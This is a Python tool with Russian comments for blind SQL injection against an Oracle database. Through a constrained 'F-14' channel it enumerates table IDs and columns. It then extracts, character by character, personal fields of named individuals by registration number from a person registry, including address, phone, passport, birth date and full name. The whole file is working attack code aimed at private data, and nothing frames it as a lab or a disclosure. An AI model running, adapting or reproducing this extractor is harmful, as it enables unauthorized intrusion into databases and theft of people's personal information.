"""Чтение полей конкретного физлица через слепой канал F-14.

Три шага, каждый — отдельная операция над схемой:
  1. идентификатор таблицы (TABLE_ID) — нужен, чтобы проверять наличие колонки
     коротким условием: `TABLE_ID=74123` короче, чем `TABLE_NAME='REESTRFL_RN'`;
  2. наличие колонки — EXISTS-проба по словарю USER_TAB_COLUMNS;
  3. значение поля строки — посимвольное чтение скалярного подзапроса.

Лимит полезной нагрузки — 100 байт, поэтому условия короткие:
    python3 person_fields.py tid REESTRFL_RN
    python3 person_fields.py cols REESTRFL_RN
    python3 person_fields.py read REESTRFL_RN 100682474 ADDRESS
    python3 person_fields.py row REESTRFL_RN 100682474 UNP FULL_NAME STATE
"""
import argparse
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from inventory import GATE, count_of, fits, truth  # noqa: E402

DATA = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                    '..', '..', 'data', 'grp'))
CACHE = os.path.join(DATA, 'person_fields.json')


def load_cache():
    if os.path.exists(CACHE):
        with open(CACHE, encoding='utf8') as fh:
            return json.load(fh)
    return {'tables': {}}


def save_cache(cache):
    os.makedirs(DATA, exist_ok=True)
    with open(CACHE, 'w', encoding='utf8') as fh:
        json.dump(cache, fh, ensure_ascii=False, indent=1)


def table_id(name):
    """TABLE_ID таблицы: OBJECT_ID в USER_OBJECTS совпадает с TABLE_ID."""
    inner = "(SELECT OBJECT_ID FROM USER_OBJECTS WHERE OBJECT_NAME='%s')" % name
    if not fits('%s BETWEEN 0 AND 999999' % inner):
        raise RuntimeError('условие не помещается в лимит поля')
    return count_of(inner, 0, 999999)


def has_column(tid, column):
    cond = ("EXISTS(SELECT 1 FROM USER_TAB_COLUMNS WHERE TABLE_ID=%d AND COLUMN_NAME='%s')"
            % (tid, column))
    if not fits(cond):
        raise RuntimeError('условие не помещается в лимит поля: %s' % cond)
    GATE.wait()
    return truth(cond)


def value_length(inner, hi=512):
    """Длина значения: LENGTH(...) BETWEEN lo AND hi."""
    def at_least(v):
        return truth('LENGTH(%s) BETWEEN %d AND %d' % (inner, v, hi))
    if not at_least(1):
        return 0
    lo, high = 1, hi
    while lo < high:
        mid = (lo + high + 1) // 2
        if at_least(mid):
            lo = mid
        else:
            high = mid - 1
    return lo


def value_at(inner, pos):
    """Символ в позиции pos: ASCII(SUBSTR(...)) между границами."""
    cond = 'ASCII(SUBSTR(%s,%d,1)) BETWEEN %%d AND %%d' % (inner, pos)

    def between(a, b):
        return truth(cond % (a, b))

    if not between(32, 126):
        # кириллица в однобайтовой кодировке базы: А-Я=192..223, а-я=224..255
        if not between(160, 255):
            return None
        lo, hi = 160, 255
    else:
        lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if between(mid, hi):
            lo = mid
        else:
            hi = mid - 1
    return chr(lo)


def read_value(inner, maxlen=128, workers=8):
    length = value_length(inner, hi=maxlen)
    if length <= 0:
        return ''
    with ThreadPoolExecutor(max_workers=workers) as pool:
        chars = list(pool.map(lambda p: value_at(inner, p), range(1, length + 1)))
    out = []
    for ch in chars:
        if ch is None:
            break
        out.append(ch)
    return ''.join(out)


def field_expr(table, column, unp):
    return "(SELECT %s FROM %s WHERE UNP='%s')" % (column, table, unp)


def cmd_tid(name):
    cache = load_cache()
    tid = table_id(name.upper())
    cache['tables'][name.upper()] = {'tableId': tid}
    save_cache(cache)
    print('%s: TABLE_ID=%d' % (name.upper(), tid))
    return tid


def cmd_cols(name, candidates):
    cache = load_cache()
    entry = cache['tables'].get(name.upper(), {})
    tid = entry.get('tableId')
    if tid is None:
        tid = cmd_tid(name)
        entry = cache['tables'][name.upper()]
    found = entry.get('columns') or []
    todo = [c for c in candidates if c not in found]
    with ThreadPoolExecutor(max_workers=8) as pool:
        results = list(pool.map(lambda c: (c, has_column(tid, c)), todo))
    for column, ok in results:
        if ok:
            found.append(column)
    entry['columns'] = sorted(found)
    cache['tables'][name.upper()] = entry
    save_cache(cache)
    print('%s: %s' % (name.upper(), ', '.join(entry['columns']) or '—'))
    return entry['columns']


def cmd_read(table, unp, column, maxlen=128):
    inner = field_expr(table.upper(), column.upper(), unp)
    if not fits('ASCII(SUBSTR(%s,1,1)) BETWEEN 32 AND 126' % inner):
        print('условие не помещается в лимит поля: %s' % inner)
        return None
    value = read_value(inner, maxlen=maxlen)
    print('%-28s %s: %s' % (table.upper(), column.upper(), value))
    return value


def cmd_row(table, unp, columns):
    out = {}
    with ThreadPoolExecutor(max_workers=4) as pool:
        results = list(pool.map(
            lambda c: (c, cmd_read(table, unp, c)), columns))
    for column, value in results:
        out[column] = value
    return out


DEFAULT_CANDIDATES = [
    'UNP', 'FULL_NAME', 'STATE', 'ADDRESS', 'ADRES', 'ADRESS', 'ADDR',
    'CITY', 'OBLAST', 'OBL', 'DISTRICT', 'DOM', 'KVARTIRA', 'INDEX',
    'PHONE', 'TEL', 'EMAIL', 'ID', 'TYPE', 'DATE_REG', 'COMMENT', 'TEXT',
    'NOTE', 'SEX', 'BIRTH', 'PASSPORT', 'NAME', 'FIO', 'REGION', 'STREET',
]


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument('mode', choices=['tid', 'cols', 'read', 'row'])
    parser.add_argument('table')
    parser.add_argument('rest', nargs='*')
    args = parser.parse_args()
    if args.mode == 'tid':
        cmd_tid(args.table)
    elif args.mode == 'cols':
        cands = args.rest or DEFAULT_CANDIDATES
        cmd_cols(args.table, cands)
    elif args.mode == 'read':
        if not args.rest:
            print('нужны УНП и колонка')
            return
        cmd_read(args.table, args.rest[0], args.rest[1] if len(args.rest) > 1 else 'UNP')
    elif args.mode == 'row':
        if not args.rest:
            print('нужны УНП и колонки')
            return
        cmd_row(args.table, args.rest[0], args.rest[1:] or DEFAULT_CANDIDATES)


if __name__ == '__main__':
    main()
